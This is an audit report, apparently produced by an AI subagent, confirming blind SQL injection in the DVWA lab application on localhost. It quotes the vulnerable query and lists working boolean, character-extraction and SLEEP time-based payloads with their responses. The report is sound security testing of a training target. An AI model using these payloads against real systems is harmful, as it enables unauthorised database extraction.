# H7 Audit — Independent re-test (sqli-blind)

**Hypothesis:** The user-ID lookup at `vulnerabilities/sqli_blind/` interpolates `id` into SQL and only returns existence boolean/404, enabling boolean or time-based blind SQL injection.

**Auditor method:** Independent subagent. Did not read verifier evidence (`H7.md`). Own payloads, own success criteria. Auth: admin/password, security cookie `low`.

**Target:** `http://localhost:4280/vulnerabilities/sqli_blind/`

---

## Source (independent read of low.php sink)

At security level low, `vulnerabilities/sqli_blind/source/low.php` builds:

```php
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
```

with `$id = $_GET['id']` unescaped. Response is only:

- row exists → HTTP 200 + `User ID exists in the database.`
- no row → HTTP 404 + `User ID is MISSING from the database.`

No row data is returned — classic blind channel.

---

## Success criteria (auditor-defined)

1. **Boolean:** Same baseline id with a true SQL predicate → "exists"/200; with a false predicate → "MISSING"/404.
2. **Boolean data bit:** Condition on `ASCII(SUBSTRING(database(),1,1))` flips response for correct vs wrong char.
3. **Time:** `IF(true, SLEEP(3), 0)` delays ~3s; `IF(false, SLEEP(3), 0)` does not.

---

## Live results

Cookie jar: PHPSESSID after login; `security=low`.

### Baselines

| Request | HTTP | Body signal | time_total |
|---------|------|-------------|------------|
| `?id=1&Submit=Submit` | 200 | User ID exists in the database. | ~0.006s |
| `?id=999&Submit=Submit` | 404 | User ID is MISSING from the database. | ~0.004s |

### Boolean-based (independent markers: 7=7 / 7=8)

```
GET .../sqli_blind/?id=1'+AND+7%3D7--+-+&Submit=Submit
→ HTTP 200  "User ID exists in the database."  (~0.005s)

GET .../sqli_blind/?id=1'+AND+7%3D8--+-+&Submit=Submit
→ HTTP 404  "User ID is MISSING from the database."  (~0.004s)
```

Equivalent expanded SQL intent:

- true: `... WHERE user_id = '1' AND 7=7-- -'`
- false: `... WHERE user_id = '1' AND 7=8-- -'`

### Boolean data extraction (database name first byte)

DVWA default DB name starts with `d` (ASCII 100).

```
id=1' AND ASCII(SUBSTRING(database(),1,1))=100-- -
→ HTTP 200  exists  (correct bit)

id=1' AND ASCII(SUBSTRING(database(),1,1))=122-- -
→ HTTP 404  MISSING  (wrong bit, 'z')
```

Proves the existence boolean is driven by injectable SQL, not merely by a numeric id whitelist.

### Time-based

```
id=1' AND IF(1=1,SLEEP(3),0)-- -
→ HTTP 404  MISSING  TIME=3.010s   (delay present)

id=1' AND IF(1=0,SLEEP(3),0)-- -
→ HTTP 404  MISSING  TIME=0.006s   (no delay)
```

Note: SLEEP returns 0, so the AND makes the predicate false and the page reports MISSING even on the slow path — expected. The ~3.0s vs ~0.006s delta is the blind time channel.

---

## Verdict

**audited-confirmed.** Independently reproduced boolean-based and time-based blind SQL injection on `vulnerabilities/sqli_blind/` at security low via the `id` GET parameter. The endpoint only exposes an existence boolean (200/exists vs 404/MISSING) and response timing; both channels are attacker-controlled through SQL predicates injected into the raw string-concatenated query.
